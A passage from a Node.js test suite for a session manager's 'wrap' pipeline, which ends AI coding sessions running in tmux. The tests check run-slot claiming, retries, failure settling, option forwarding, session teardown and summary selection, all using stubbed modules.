        // The Retry — same session, previous run blocked before committing.
        await sessions.triggerWrap('prime-test', {
          resumeFrom: { 'memory-update': { output: { capturedText: 'forged again' }, capturedAt: Date.now() } }
        });
        assert.ok(seen[1] && seen[1]['memory-update'], 'the Retry receives the blocked run\'s capture');
        assert.equal(seen[1]['memory-update'].output.capturedText, '## Summary\nreal',
          'and it is the server\'s record of that run, not the body\'s');
      } finally {
        wrapPipelineMod.runWrapPipeline = realRun;
        wrapRunRegistry._resetForTests();
      }
    });

    it('#583 — a pipeline that throws still frees the single-flight slot and records the failure', async () => {
      const project = store.projects.getByName('prime-test');
      store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'trigger-wrap-throw-slot-test'
      });
      const wrapPipelineMod = require('../lib/wrap-pipeline');
      const wrapRunRegistry = require('../lib/wrap-run-registry');
      wrapRunRegistry._resetForTests();
      const realRun = wrapPipelineMod.runWrapPipeline;
      wrapPipelineMod.runWrapPipeline = async () => { throw new Error('pipeline exploded'); };

      try {
        const result = await sessions.triggerWrap('prime-test');
        assert.equal(result.ok, false);
        assert.match(result.error, /pipeline exploded/);

        const status = sessions.getWrapRunStatus('prime-test');
        assert.equal(status.running, false, 'a thrown pipeline must not leave the slot claimed');
        assert.ok(status.result && status.result.error.includes('pipeline exploded'),
          'the failure is recorded for the reattach path');

        // The slot is genuinely free — a retry starts a new pipeline.
        wrapPipelineMod.runWrapPipeline = async () => (
          { ok: true, blockedAt: null, results: [], commitSha: null, summary: null, error: null }
        );
        const retry = await sessions.triggerWrap('prime-test');
        assert.equal(retry.ok, true, 'retry after a thrown pipeline is not locked out');
      } finally {
        wrapPipelineMod.runWrapPipeline = realRun;
        wrapRunRegistry._resetForTests();
      }
    });

    it('#185 — a throw AFTER the pipeline still settles the run and ends its subscribers', async () => {
      // `finish` is the run's only terminal transition: it clears `running`,
      // appends `run-done`, and ends every open stream subscriber. It used to
      // sit outside any `finally`, so a throw in the reporting BETWEEN the
      // pipeline returning and that call — the lifecycle transition, tmux
      // teardown, the shape lookup — left the slot claimed until the 30-minute
      // stale takeover and every SSE socket hanging with no terminal frame.
      const project = store.projects.getByName('prime-test');
      store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'trigger-wrap-post-pipeline-throw'
      });
      const wrapPipelineMod = require('../lib/wrap-pipeline');
      const wrapDefaultPipelineMod = require('../lib/wrap-default-pipeline');
      const wrapRunRegistry = require('../lib/wrap-run-registry');
      wrapRunRegistry._resetForTests();
      const realRun = wrapPipelineMod.runWrapPipeline;
      const realShape = wrapDefaultPipelineMod.wrapShape;
      // The subscriber attaches to the run UNDER TEST, from inside the pipeline
      // stub — the only moment the run exists and is still running. A previous
      // attempt subscribed to a separate probe run and ended it before
      // `triggerWrap` ever started, so nothing observed the throw it names;
      // the assertion was true for the wrong reason, which is the same defect
      // as the dead counter it replaced.
      let ended = 0;
      let subscribed = false;
      wrapPipelineMod.runWrapPipeline = async () => {
        const { runId } = sessions.getWrapRunStatus('prime-test');
        const sub = wrapRunRegistry.subscribe('prime-test', runId, {
          onEvent: () => {},
          onEnd: () => { ended += 1; }
        });
        subscribed = sub.ok;
        return { ok: true, blockedAt: null, results: [], commitSha: null, summary: null, error: null };
      };
      // A throw in the reporting, not in the pipeline: the wrap itself ran.
      wrapDefaultPipelineMod.wrapShape = () => { throw new Error('reporting exploded'); };

      try {
        // The run is detached from any request now (the wrap POST answers 202),
        // so a throw has no caller to reject to: `triggerWrap` resolves with the
        // outcome the registry recorded, and the two must agree.
        const outcome = await sessions.triggerWrap('prime-test');
        assert.equal(outcome.ok, false);
        assert.match(outcome.error, /reporting threw/);

        const status = sessions.getWrapRunStatus('prime-test');
        assert.equal(status.result.error, outcome.error, 'the caller and the registry report the same outcome');
        assert.equal(status.running, false, 'the slot must not outlive the run');
        assert.ok(status.result && /reporting threw/.test(status.result.error),
          'and the recorded outcome names the reporting failure, not a wrap failure');
        assert.equal(subscribed, true,
          'the fixture must actually attach to the run under test, or this measures nothing');
        assert.equal(ended, 1,
          'the finally-path finish must end the open stream subscriber — a socket that '
          + 'outlives its run waits forever for a terminal frame that never comes');

        // A new wrap is not locked out.
        wrapDefaultPipelineMod.wrapShape = realShape;
        wrapPipelineMod.runWrapPipeline = async () => (
          { ok: true, blockedAt: null, results: [], commitSha: null, summary: null, error: null }
        );
        const retry = await sessions.triggerWrap('prime-test');
        assert.equal(retry.ok, true);
      } finally {
        wrapPipelineMod.runWrapPipeline = realRun;
        wrapDefaultPipelineMod.wrapShape = realShape;
        wrapRunRegistry._resetForTests();
      }
    });

    it('startWrap returns the claimed run before the pipeline finishes, and done carries its outcome', async () => {
      // The wrap POST answers 202 from this call. If it awaited the pipeline the
      // browser would again learn the run's id only when the run was over — the
      // frozen-drawer-on-Retry shape.
      const project = store.projects.getByName('prime-test');
      store.sessions.start({ projectId: project.id, engineId: 'claude', tmuxSession: 'start-wrap-detached' });
      const wrapPipelineMod = require('../lib/wrap-pipeline');
      const wrapRunRegistry = require('../lib/wrap-run-registry');
      wrapRunRegistry._resetForTests();
      const realRun = wrapPipelineMod.runWrapPipeline;
      let release;
      const gate = new Promise((resolve) => { release = resolve; });
      wrapPipelineMod.runWrapPipeline = async () => {
        await gate;
        return { ok: false, blockedAt: 'test', results: [], commitSha: null, summary: null, error: null };
      };
      try {
        const started = sessions.startWrap('prime-test');
        assert.equal(started.ok, true);
        assert.match(started.runId, /^[0-9a-f]{32}$/);
        const live = sessions.getWrapRunStatus('prime-test');
        assert.equal(live.running, true, 'the run is claimed and still running when startWrap returns');
        assert.equal(live.runId, started.runId);

        const second = sessions.startWrap('prime-test');
        assert.equal(second.ok, false);
        assert.equal(second.code, 'WRAP_IN_PROGRESS');
        assert.equal(second.done, undefined, 'a refusal claims nothing, so it has nothing to wait on');

        release();
        const outcome = await started.done;
        assert.equal(outcome.runId, started.runId);
        assert.equal(outcome.pipelineResult.blockedAt, 'test');
        assert.equal(sessions.getWrapRunStatus('prime-test').running, false);
      } finally {
        release();
        wrapPipelineMod.runWrapPipeline = realRun;
        wrapRunRegistry._resetForTests();
      }
    });

    it('startWrap refuses without claiming when there is no project or no active session', () => {
      const wrapRunRegistry = require('../lib/wrap-run-registry');
      wrapRunRegistry._resetForTests();
      const noProject = sessions.startWrap('no-such-project-start-wrap');
      assert.equal(noProject.ok, false);
      assert.match(noProject.error, /not found/);
      assert.equal(wrapRunRegistry.get('no-such-project-start-wrap').runId, null);
    });

    it('a throw BEFORE the pipeline runs still settles the run, and says nothing was committed', async () => {
      // The version record and the resume decision run after the claim. While
      // the POST awaited the pipeline, a throw there surfaced as a 500; with the
      // run detached it would strand the slot and reject with nobody listening.
      const project = store.projects.getByName('prime-test');
      store.sessions.start({ projectId: project.id, engineId: 'claude', tmuxSession: 'start-wrap-prepipeline-throw' });
      const wrapPipelineMod = require('../lib/wrap-pipeline');
      const wrapRunRegistry = require('../lib/wrap-run-registry');
      wrapRunRegistry._resetForTests();
      const realResume = wrapPipelineMod.resumableContentResults;
      const realRun = wrapPipelineMod.runWrapPipeline;
      let pipelineCalls = 0;
      wrapPipelineMod.resumableContentResults = () => { throw new Error('resume exploded'); };
      wrapPipelineMod.runWrapPipeline = async () => {
        pipelineCalls += 1;
        return { ok: true, blockedAt: null, results: [], commitSha: null, summary: null, error: null };
      };
      try {
        const started = sessions.startWrap('prime-test');
        assert.equal(started.ok, true);
        const outcome = await started.done;
        assert.equal(outcome.ok, false);
        assert.match(outcome.error, /before its pipeline ran/);
        assert.equal(pipelineCalls, 0);
        const status = sessions.getWrapRunStatus('prime-test');
        assert.equal(status.running, false, 'the slot is released');
        assert.equal(status.result.error, outcome.error);
      } finally {
        wrapPipelineMod.resumableContentResults = realResume;
        wrapPipelineMod.runWrapPipeline = realRun;
        wrapRunRegistry._resetForTests();
      }
    });

    it('forwards triggerWrap options to runWrapPipeline (#139 Chunk 10)', async () => {
      const project = store.projects.getByName('prime-test');
      store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'trigger-wrap-pipeline-options-test'
      });

      // Capture the options the runner receives by patching the module
      // export. The runner's full execution is exercised in
      // wrap-pipeline tests; here we only pin the options-threading
      // contract introduced in Chunk 10.
      const wrapPipelineMod = require('../lib/wrap-pipeline');
      const realRun = wrapPipelineMod.runWrapPipeline;
      let receivedOptions;
      wrapPipelineMod.runWrapPipeline = async (projectName, options) => {
        receivedOptions = options;
        return {
          ok: true,
          blockedAt: null,
          results: [],
          commitSha: null,
          summary: null,
          error: null
        };
      };

      try {
        // `keepSessionRunning` (#1558) also keeps the session for the next call.
        const opts = {
          skipTests: true,
          prHandling: { '42': 'merge' },
          keepSessionRunning: true
        };
        await sessions.triggerWrap('prime-test', opts);
        // #583 amended the threading contract: user options pass through
        // unchanged, PLUS server-owned keys ride along — the wrap-run
        // registry's progress hook, (#1404) the server's own record of what a
        // Retry may reuse, (#1707) the registry's cancel hooks, and (#1708) the
        // source of the resolved keep-running answer. Nothing else.
        const { onStepEvent, resumeFrom, wrapRunId, admitStep, isCancelRequested, controlGate, keepSource, ...userOptions } = receivedOptions;
        assert.deepEqual(userOptions, opts,
          'user options must reach runWrapPipeline unchanged');
        assert.equal(typeof onStepEvent, 'function', 'has onStepEvent');
        assert.equal(resumeFrom, null, 'no blocked predecessor for this session, so nothing to reuse');
        assert.equal(typeof admitStep, 'function', 'has the cancel admission hook');
        assert.equal(typeof isCancelRequested, 'function', 'has the cancel read');
        assert.equal(typeof controlGate, 'function', 'has the #1861 control gate');
        assert.equal(keepSource, 'request', 'the request decided keep-running');

        // Omitted options still reach the runner carrying ONLY the server's
        // keys — no user keys invented.
        receivedOptions = 'sentinel-not-set';
        await sessions.triggerWrap('prime-test');
        assert.deepEqual(Object.keys(receivedOptions).sort(),
          ['admitStep', 'controlGate', 'isCancelRequested', 'keepSessionRunning', 'keepSource', 'onStepEvent', 'resumeFrom', 'wrapRunId'],
          'omitted options add only the #583/#185 progress hook, the #1404 resume record, the #1585 run id, '
            + 'the #1707 cancel hooks and the #1708 resolved keep-running answer');
        assert.equal(receivedOptions.keepSessionRunning, false, 'resolved to the default: end the session');
        assert.equal(receivedOptions.keepSource, 'default');

        // That wrap finished and ended the session (#1558); start another.
        store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'trigger-wrap-pipeline-options-test-2'
        });
        receivedOptions = 'sentinel-not-set';

        // A caller-supplied hook (an HTTP body can only carry JSON,
        // but defend the seam) can never displace the registry hook.
        await sessions.triggerWrap('prime-test', { onStepEvent: 'not-a-function' });
        assert.equal(typeof receivedOptions.onStepEvent, 'function',
          'caller options must not override the registry progress hook');
      } finally {
        wrapPipelineMod.runWrapPipeline = realRun;
      }
    });

    it('wrapV2 absent from projConfig (older on-disk state) routes to the pipeline', async () => {
      // Older project.json files written before #139 don't carry a
      // `wrapV2` field. The retired flag is no longer consulted at all,
      // so absence-of-flag runs the pipeline like everything else.
      const wrapPipelineMod = require('../lib/wrap-pipeline');
      const originalRun = wrapPipelineMod.runWrapPipeline;
      wrapPipelineMod.runWrapPipeline = async () => EMPTY_PIPELINE_RESULT;

      const project = store.projects.getByName('prime-test');
      const cfgPath = path.join(project.path, '.tangleclaw', 'project.json');
      fs.mkdirSync(path.dirname(cfgPath), { recursive: true });
      // Persist a config that explicitly OMITS wrapV2.
      const cfgNoFlag = JSON.parse(JSON.stringify(store.projectConfig.load(project.path)));
      delete cfgNoFlag.wrapV2;
      fs.writeFileSync(cfgPath, JSON.stringify(cfgNoFlag, null, 2));

      store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'trigger-wrap-pipeline-absent-test'
      });

      try {
        const result = await sessions.triggerWrap('prime-test');
        // The pipeline ran → no tmux command sent; pipelineResult present.
        assert.equal(sentCommand, null, 'the pipeline path must not send any tmux command');
        assert.ok(result.pipelineResult, 'absent wrapV2 must run the pipeline');
      } finally {
        wrapPipelineMod.runWrapPipeline = originalRun;
      }
    });

    // #139 Chunk 11a — session-lifecycle transition. A successful
    // wrap that produced a commit ends the session record (status
    // 'wrapped'), kills tmux, releases doc locks, and clears caches —
    // symmetric with the legacy `completeWrap` teardown minus
    // `_autoCommitIfDirty` (the pipeline's commit step already flushed). Since
    // #1558 a finished run ends the session whether or not it committed,
    // unless the operator kept it; halted and thrown runs leave it active.
    describe('wrap lifecycle transition (#139 Chunk 11a)', () => {
      let wrapPipelineMod;
      let originalRun;
      let originalKill;
      let originalReleaseBySession;
      let killCalls;
      let releaseCalls;

      beforeEach(() => {
        wrapPipelineMod = require('../lib/wrap-pipeline');
        originalRun = wrapPipelineMod.runWrapPipeline;
        originalKill = tmux.killSession;
        originalReleaseBySession = store.documentLocks.releaseBySession;
        killCalls = [];
        releaseCalls = [];
        tmux.killSession = (name) => { killCalls.push(name); };
        store.documentLocks.releaseBySession = (sid) => { releaseCalls.push(sid); return 0; };

        const project = store.projects.getByName('prime-test');
      });

      afterEach(() => {
        wrapPipelineMod.runWrapPipeline = originalRun;
        tmux.killSession = originalKill;
        store.documentLocks.releaseBySession = originalReleaseBySession;
      });

      /**
       * Stub runWrapPipeline to return a fixed result so the test can
       * pin the lifecycle behavior without exercising real step handlers.
       */
      function stubPipeline(result) {
        wrapPipelineMod.runWrapPipeline = async () => result;
      }

      it('ok + commitSha → wraps the session and runs full teardown', async () => {
        const project = store.projects.getByName('prime-test');
        const session = store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-lifecycle-ok'
        });

        stubPipeline({
          ok: true,
          blockedAt: null,
          results: [
            { stepId: 'memory-update', kind: 'ai-content', status: 'done',
              output: { parsedFields: { summary: 'wrapped via the pipeline' } }, blockers: [] }
          ],
          commitSha: 'abc123',
          summary: null,
          error: null
        });

        const result = await sessions.triggerWrap('prime-test');
        assert.equal(result.ok, true);

        const active = store.sessions.getActive(project.id);
        assert.equal(active, null, 'session must no longer be active');

        // getLatest orders by started_at DESC; sessions created in the
        // same second tie. Find this test's wrapped record by id.
        const wrappeds = store.sessions.list(project.id, { status: 'wrapped', limit: 100 });
        const wrapped = wrappeds.find((s) => s.id === session.id);
        assert.ok(wrapped, 'wrapped session record must exist');
        assert.equal(wrapped.status, 'wrapped');
        assert.equal(wrapped.wrapSummary, 'wrapped via the pipeline');
        assert.deepEqual(killCalls, ['wrap-pipeline-lifecycle-ok'], 'tmux session killed');
        assert.deepEqual(releaseCalls, [session.id], 'doc locks released for this session');
        assert.equal(result.lifecycleCompleted, true, 'and it says the record was written');
      });

      it('ok + commitSha but the session was killed mid-wrap → reports no lifecycle', async () => {
        // The pipeline runs for minutes and the operator can press Kill inside
        // that window, so the row it started against can end before it finishes.
        // The transition map then refuses the wrap and NOTHING is written — so
        // `lifecycleCompleted` must be derived from that write rather than
        // asserted beside it, or the only record of the wrap says the opposite
        // of what happened.
        const project = store.projects.getByName('prime-test');
        const session = store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-lifecycle-raced'
        });

        stubPipeline({
          ok: true,
          blockedAt: null,
          results: [
            { stepId: 'memory-update', kind: 'ai-content', status: 'done',
              output: { parsedFields: { summary: 'wrapped via the pipeline' } }, blockers: [] }
          ],
          commitSha: 'abc123',
          summary: null,
          error: null
        });
        // Kill it while the pipeline is "running" — the real window.
        wrapPipelineMod.runWrapPipeline = async () => {
          store.sessions.kill(session.id, 'operator pressed Kill mid-wrap');
          return {
            ok: true, blockedAt: null, commitSha: 'abc123', summary: null, error: null,
            results: [
              { stepId: 'memory-update', kind: 'ai-content', status: 'done',
                output: { parsedFields: { summary: 'wrapped via the pipeline' } }, blockers: [] }
            ]
          };
        };

        const result = await sessions.triggerWrap('prime-test');
        assert.equal(result.ok, true, 'the PIPELINE succeeded — that part is true');
        assert.equal(result.lifecycleCompleted, false,
          'but no session record was written, and the result must say so');

        const row = store.sessions.get(session.id);
        assert.equal(row.status, 'killed');
        assert.equal(row.wrapSummary, null, 'a refused wrap records no summary');
      });

      // #1558 changed this contract: a finished run with nothing to commit is a
      // completed wrap (the session's work merged by PR first, or the wrap's
      // writes are ignored), so it ends the session like a committed one.
      it('ok + null commitSha (nothing to commit) → wraps the session and runs full teardown', async () => {
        const project = store.projects.getByName('prime-test');
        const session = store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-lifecycle-clean'
        });

        stubPipeline({
          ok: true,
          blockedAt: null,
          results: [],
          commitSha: null,
          summary: null,
          error: null
        });

        const result = await sessions.triggerWrap('prime-test');
        assert.equal(result.ok, true);
        assert.equal(result.lifecycleCompleted, true);
        assert.equal(store.sessions.getActive(project.id), null, 'session must no longer be active');
        assert.equal(findWrappedById(project.id, session.id).status, 'wrapped');
        assert.deepEqual(killCalls, ['wrap-pipeline-lifecycle-clean'], 'tmux session killed');
        assert.deepEqual(releaseCalls, [session.id], 'doc locks released for this session');
      });

      it('ok + keepSessionRunning → session stays active, with or without a commit', async () => {
        const project = store.projects.getByName('prime-test');
        const session = store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-lifecycle-kept'
        });

        for (const commitSha of [null, 'abc123']) {
          stubPipeline({ ok: true, blockedAt: null, results: [], commitSha, summary: null, error: null });
          const result = await sessions.triggerWrap('prime-test', { keepSessionRunning: true });
          assert.equal(result.ok, true);
          assert.equal(result.lifecycleCompleted, false);
          assert.equal(result.sessionKept, true);
          assert.equal(store.sessions.getActive(project.id).id, session.id, 'session must remain active when kept');
        }
        assert.deepEqual(killCalls, [], 'tmux not killed when the session is kept');
        assert.deepEqual(releaseCalls, [], 'doc locks not released when the session is kept');
      });

      it('halted (!ok) → session stays active', async () => {
        const project = store.projects.getByName('prime-test');
        store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-lifecycle-halted'
        });

        stubPipeline({
          ok: false,
          blockedAt: 'commit',
          results: [
            { stepId: 'commit', kind: 'commit', status: 'blocked', output: null, blockers: ['pre-commit hook rejected'] }
          ],
          // Commit step that blocked never set its own output.commitSha
          // but the runner could theoretically have surfaced one from a
          // prior step. Pin: a halt always preserves the session.
          commitSha: 'abc123',
          summary: null,
          error: null
        });

        const result = await sessions.triggerWrap('prime-test');
        assert.equal(result.ok, false);
        const active = store.sessions.getActive(project.id);
        assert.ok(active, 'session must remain active on halted wrap');
        assert.deepEqual(killCalls, [], 'tmux not killed on halted wrap');
      });

      it('runner thrown → session stays active', async () => {
        const project = store.projects.getByName('prime-test');
        store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-lifecycle-thrown'
        });

        wrapPipelineMod.runWrapPipeline = async () => { throw new Error('boom'); };

        const result = await sessions.triggerWrap('prime-test');
        assert.equal(result.ok, false);
        assert.ok(result.error.includes('boom'));
        const active = store.sessions.getActive(project.id);
        assert.ok(active, 'session must remain active when the runner throws');
        assert.deepEqual(killCalls, [], 'tmux not killed when the runner throws');
      });

      /**
       * Find this test's just-wrapped session record by id. `getLatest`
       * ties on `started_at` when sessions are created in the same
       * second, so we list by status and pick by id.
       */
      function findWrappedById(projectId, sessionId) {
        const wrappeds = store.sessions.list(projectId, { status: 'wrapped', limit: 200 });
        return wrappeds.find((s) => s.id === sessionId);
      }

      it('summary: parsedFields.summary wins over capturedText', async () => {
        const project = store.projects.getByName('prime-test');
        const session = store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-lifecycle-summary-parsed'
        });

        stubPipeline({
          ok: true,
          blockedAt: null,
          results: [
            // First result has capturedText only — would be a fallback hit.
            { stepId: 'changelog-update', kind: 'ai-content', status: 'done',
              output: { capturedText: 'raw text' }, blockers: [] },
            // Second result has parsedFields.summary — should win.
            { stepId: 'memory-update', kind: 'ai-content', status: 'done',
              output: { parsedFields: { summary: 'parsed summary text' } }, blockers: [] }
          ],
          commitSha: 'abc123',
          summary: null,
          error: null
        });

        await sessions.triggerWrap('prime-test');
        const wrapped = findWrappedById(project.id, session.id);
        assert.ok(wrapped, 'wrapped session record must exist');
        assert.equal(wrapped.wrapSummary, 'parsed summary text');
      });

      it('summary: capturedText is fallback when no parsedFields.summary', async () => {
        const project = store.projects.getByName('prime-test');
        const session = store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-lifecycle-summary-captured'
        });

        stubPipeline({
          ok: true,
          blockedAt: null,
          results: [
            { stepId: 'changelog-update', kind: 'ai-content', status: 'done',
              output: { capturedText: 'just captured text' }, blockers: [] }
          ],
          commitSha: 'def456',
          summary: null,
          error: null
        });

        await sessions.triggerWrap('prime-test');
        const wrapped = findWrappedById(project.id, session.id);
        assert.ok(wrapped, 'wrapped session record must exist');
        assert.equal(wrapped.wrapSummary, 'just captured text');
      });

      it('summary: null when no step output carries summary signal', async () => {
        const project = store.projects.getByName('prime-test');
        const session = store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-lifecycle-summary-null'
        });

        stubPipeline({
          ok: true,
          blockedAt: null,
          results: [
            { stepId: 'commit', kind: 'commit', status: 'done', output: { commitSha: 'abc' }, blockers: [] }
          ],
          commitSha: 'abc',
          summary: null,
          error: null
        });

        await sessions.triggerWrap('prime-test');
        const wrapped = findWrappedById(project.id, session.id);
        assert.ok(wrapped, 'wrapped session record must exist');
        assert.equal(wrapped.wrapSummary, null);
      });

      it('tmux.killSession failure is non-fatal — session still wraps', async () => {
        const project = store.projects.getByName('prime-test');
        store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-lifecycle-tmux-throws'
        });

        tmux.killSession = () => { throw new Error('tmux gone'); };

        stubPipeline({
          ok: true,
          blockedAt: null,
          results: [],
          commitSha: 'abc',
          summary: null,
          error: null
        });

        const result = await sessions.triggerWrap('prime-test');
        assert.equal(result.ok, true);
        const active = store.sessions.getActive(project.id);
        assert.equal(active, null, 'session must still be wrapped despite tmux.killSession throwing');
        assert.deepEqual(releaseCalls.length, 1, 'doc-lock release still attempted after tmux failure');
      });

      it('store.sessions.wrap failure is non-fatal — teardown still runs', async () => {
        const project = store.projects.getByName('prime-test');
        const session = store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-lifecycle-wrap-throws'
        });

        // Stub store.sessions.wrap to throw — verifies the helper's
        // try/catch isolates the wrap call from the rest of teardown.
        const originalWrap = store.sessions.wrap;
        store.sessions.wrap = () => { throw new Error('wrap update boom'); };

        stubPipeline({
          ok: true,
          blockedAt: null,
          results: [],
          commitSha: 'abc',
          summary: null,
          error: null
        });

        try {
          const result = await sessions.triggerWrap('prime-test');
          // The runner returned ok:true so _runClaimedWrap also returns
          // ok:true — the wrap-update throw is swallowed inside the
          // teardown helper and surfaces only via log.warn.
          assert.equal(result.ok, true);
          assert.deepEqual(killCalls.length, 1, 'tmux kill still attempted after wrap-update failure');
          assert.deepEqual(releaseCalls.length, 1, 'doc-lock release still attempted after wrap-update failure');
        } finally {
          store.sessions.wrap = originalWrap;
          // Drain the still-active row so afterEach's cleanup doesn't trip.
          const active = store.sessions.getActive(project.id);
          if (active) originalWrap(active.id, 'test cleanup');
          else originalWrap(session.id, 'test cleanup');
        }
      });

      it('second triggerWrap after a successful wrap returns "No active session"', async () => {
        const project = store.projects.getByName('prime-test');
        store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-lifecycle-idempotent'
        });

        stubPipeline({
          ok: true,
          blockedAt: null,
          results: [],
          commitSha: 'first-sha',
          summary: null,
          error: null
        });

        const first = await sessions.triggerWrap('prime-test');
        assert.equal(first.ok, true, 'first wrap succeeds');

        // Second invocation: session is no longer active, so the
        // entry-point pre-check rejects before reaching the runner.
        // Pins the idempotency contract at the call-site level.
        const callCountBefore = killCalls.length;
        const second = await sessions.triggerWrap('prime-test');
        assert.equal(second.ok, false);
        assert.ok(second.error && second.error.includes('No active session'),
          'second wrap returns no-active-session error');
        assert.equal(killCalls.length, callCountBefore,
          'tmux kill must not run a second time');
      });

      it('releaseBySession failure is non-fatal — session still wraps', async () => {
        const project = store.projects.getByName('prime-test');
        store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-lifecycle-locks-throw'
        });

        store.documentLocks.releaseBySession = () => { throw new Error('lock release boom'); };

        stubPipeline({
          ok: true,
          blockedAt: null,
          results: [],
          commitSha: 'abc',
          summary: null,
          error: null
        });

        const result = await sessions.triggerWrap('prime-test');
        assert.equal(result.ok, true);
        const active = store.sessions.getActive(project.id);
        assert.equal(active, null, 'session must still be wrapped despite releaseBySession throwing');
        assert.deepEqual(killCalls.length, 1, 'tmux kill still attempted after lock-release failure');
      });
    });

    // The two wrap teardowns emit the same messages, and both can touch one
    // session in a single wrap, so `path` in the structured context is the only
    // thing in the log that says which finalizer ran. Derived from the function
    // bodies rather than a list of today's strings: a log line added later is
    // covered the moment it is written, which a roster of known messages is not.
    describe('every wrap-teardown log line names its path', () => {
      const SRC = fs.readFileSync(require.resolve('../lib/sessions.js'), 'utf8');

      /**
       * Every `log.*(...)` call in a body, each sliced to its balanced close.
       * @param {string} body - A function body.
       * @returns {string[]} The call expressions.
       */
      const logCalls = (body) => {
        const out = [];
        for (let i = body.indexOf('log.'); i !== -1; i = body.indexOf('log.', i + 1)) {
          const open = body.indexOf('(', i);
          let depth = 0;
          for (let j = open; j < body.length; j++) {
            if (body[j] === '(') depth++;
            else if (body[j] === ')' && --depth === 0) { out.push(body.slice(i, j + 1)); break; }
          }
        }
        return out;
      };

      for (const [fn, path] of [['_completePipelineWrap', 'pipeline'], ['completeWrap', 'finalize']]) {
        it(`${fn} stamps path: '${path}' on all of them`, () => {
          const calls = logCalls(liftBody(SRC, `function ${fn}(`));
          assert.ok(calls.length > 0, `${fn} must emit log lines for this to pin anything`);
          for (const call of calls) {
            assert.match(call, new RegExp(`path: '${path}'`),
              `this ${fn} log line does not say which teardown it came from: ${call.slice(0, 90)}`);
          }
        });
      }
    });

    // Retirement pins for the `wrapV2` flag itself — the flag is no
    // longer seeded into fresh configs, and a fresh project (no on-disk
    // config at all) runs the pipeline. The legacy-opt-out byte-equal
    // NL-prompt pins that lived here asserted deleted behavior and were
    // consolidated into the opt-out-retired pins earlier in this block.
    describe('wrapV2 flag retired', () => {
      it('DEFAULT_PROJECT_CONFIG no longer carries a wrapV2 key', () => {
        assert.equal('wrapV2' in store.DEFAULT_PROJECT_CONFIG, false,
          'the retired flag must not be re-seeded into project configs');
      });

      it('a fresh project (no on-disk config) runs the pipeline', async () => {
        const wrapPipelineMod = require('../lib/wrap-pipeline');
        const originalRun = wrapPipelineMod.runWrapPipeline;
        wrapPipelineMod.runWrapPipeline = async () => EMPTY_PIPELINE_RESULT;

        const project = store.projects.getByName('prime-test');

        // Wipe any prior project.json so this test asserts the
        // fresh-project path.
        const cfgPath = path.join(project.path, '.tangleclaw', 'project.json');
        if (fs.existsSync(cfgPath)) fs.unlinkSync(cfgPath);

        store.sessions.start({
          projectId: project.id,
          engineId: 'claude',
          tmuxSession: 'wrap-pipeline-default-fresh-test'
        });

        try {
          const result = await sessions.triggerWrap('prime-test');
          assert.equal(sentCommand, null, 'the pipeline path must not send any tmux command');
          assert.ok(result.pipelineResult, 'fresh project must run the pipeline');
        } finally {
          wrapPipelineMod.runWrapPipeline = originalRun;
        }
      });
    });
  });

  describe('wrap state persistence (#91)', () => {
    let sessions;
    const tmux = require('../lib/tmux');
    let originalHasSession, originalCapturePane, originalKillSession, originalProbeSession;

    before(() => {
      sessions = require('../lib/sessions');
    });

    beforeEach(() => {
      originalHasSession = tmux.hasSession;
      originalCapturePane = tmux.capturePane;
      originalKillSession = tmux.killSession;
      originalProbeSession = tmux.probeSession;
      tmux.hasSession = () => true;
      // The wrapping path asks `probeSession`, not `hasSession` (#908) — the
      // seam moved when the branch learned to distinguish "tmux said the pane is
      // gone" from "tmux never answered". Re-pointed, not relaxed: this stub
      // still means exactly what `hasSession = () => true` meant, an ANSWERED
      // liveness of true.
      tmux.probeSession = () => ({ live: true, answered: true, cause: null });
      tmux.capturePane = () => ['line1', 'line2', 'line3'];
      tmux.killSession = () => {};
    });

    afterEach(() => {
      tmux.hasSession = originalHasSession;
      tmux.capturePane = originalCapturePane;
      tmux.killSession = originalKillSession;
      tmux.probeSession = originalProbeSession;
      // Cleanup live sessions
      const project = store.projects.getByName('prime-test');
      if (project) {
        const active = store.sessions.getActive(project.id);
        if (active) store.sessions.kill(active.id, 'test cleanup');
      }
    });

    it('getSessionStatus keeps reporting a session that is mid-wrap as live', () => {
      // The wrap runs for minutes and the session page polls throughout it. The
      // row stays `active` for the duration, so the read must keep saying the
      // session is there — a read that went `active: false` mid-wrap would make
      // the page declare the session over while the pipeline was still running.
      const project = store.projects.getByName('prime-test');
      store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'wrap-stays-active-test'
      });

      const status = sessions.getSessionStatus('prime-test');
      assert.equal(status.active, true);
      assert.equal(status.wrapping, undefined,
        'this route reports no wrap state at all — the run registry is where a '
        + 'running pipeline lives, and wiring the card to it is #1034 chunk 02');
    });

    it('does not export WRAP_TIMEOUT_MS or _wrapStartTimes — server-side timeout removed', () => {
      assert.equal(sessions.WRAP_TIMEOUT_MS, undefined);
      assert.equal(sessions._wrapStartTimes, undefined);
    });
  });

  describe('getSessionHistory', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns error for unknown project', () => {
      const result = sessions.getSessionHistory('nonexistent');
      assert.deepEqual(result.sessions, []);
